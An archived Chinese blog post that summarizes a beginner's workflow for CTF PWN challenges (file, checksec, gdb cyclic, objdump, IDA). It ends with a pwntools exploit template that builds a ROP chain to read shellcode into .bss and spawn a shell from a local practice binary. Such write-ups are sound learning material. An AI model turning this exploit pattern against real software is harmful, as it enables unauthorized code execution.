---
title: 【PWN】第一次做PWN题的一些总结
author: y1ng
blog_name: y1ng's Blog
blog_url: https://y1ng.org/
source_url: https://y1ng.org/2019/09/19/articles/2019/09/19/1568825389736.html
published_at: '2019-09-18'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- PWN
summary: 一些步骤总结第一次做PWN题，实际操作，感觉还是挺有趣的，虽然也有些套路的性质 file proc 看程序的位数，是否为动态链接 chmod 777 proc & ./proc 运行程序，观察程序的输入输出特征，以及字符串，便于定位
  checksec proc 看程序的保护机制，针对不同的保护机制设计不同的攻击思路和绕...
license: 版权归原作者所有
content_hash: sha256:88a2968d180d40afb1dd7d667cf5596a8fd638334add4419969f7433051919ab
---

> **原文标题**：【PWN】第一次做PWN题的一些总结
> **作者 / 博客**：y1ng（[y1ng's Blog](https://y1ng.org/)）
> **原文链接**：<https://y1ng.org/2019/09/19/articles/2019/09/19/1568825389736.html>
> **发布日期**：2019-09-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 一些步骤总结

第一次做PWN题，实际操作，感觉还是挺有趣的，虽然也有些套路的性质

- file proc

  - 看程序的位数，是否为动态链接
- chmod 777 proc & ./proc

  - 运行程序，观察程序的输入输出特征，以及字符串，便于定位

- checksec proc
  - 看程序的保护机制，针对不同的保护机制设计不同的攻击思路和绕过方法

- gdb ./proc

  - cyclic 100，直接start contin 输入，看返回地址泄漏

- objdump -R ./proc
- objdump -D ./proc

  - 看反汇编代码

- IDA查看反汇编伪C代码
- exp编写示例：

  ```python
  from pwn import  *

  import time

  # Settings at first

  bss_addr =  0x804A024

  proc =  './static'

  ## Using binary to automatically set context

  context.binary = proc

  # Generate shelllcode

  shellcode = asm(shellcraft.sh())

  # Interactive with proc

  p = process(proc)

  p.recvuntil('Welcome to zsctf!')

  # In this example, we use rop to exploit

  rop = ROP(proc)

  ## To read(), args 0 means standard input

  rop.read(0, bss_addr +  0x100, len(shellcode))

  rop.call(bss_addr +  0x100)

  ## When this statement excute, turn to read(), waiting for inputs

  p.send('a'*20  +  str(rop))

  time.sleep(1)

  p.send(shellcode)

  # Interactive with proc

  p.interactive()
  ```
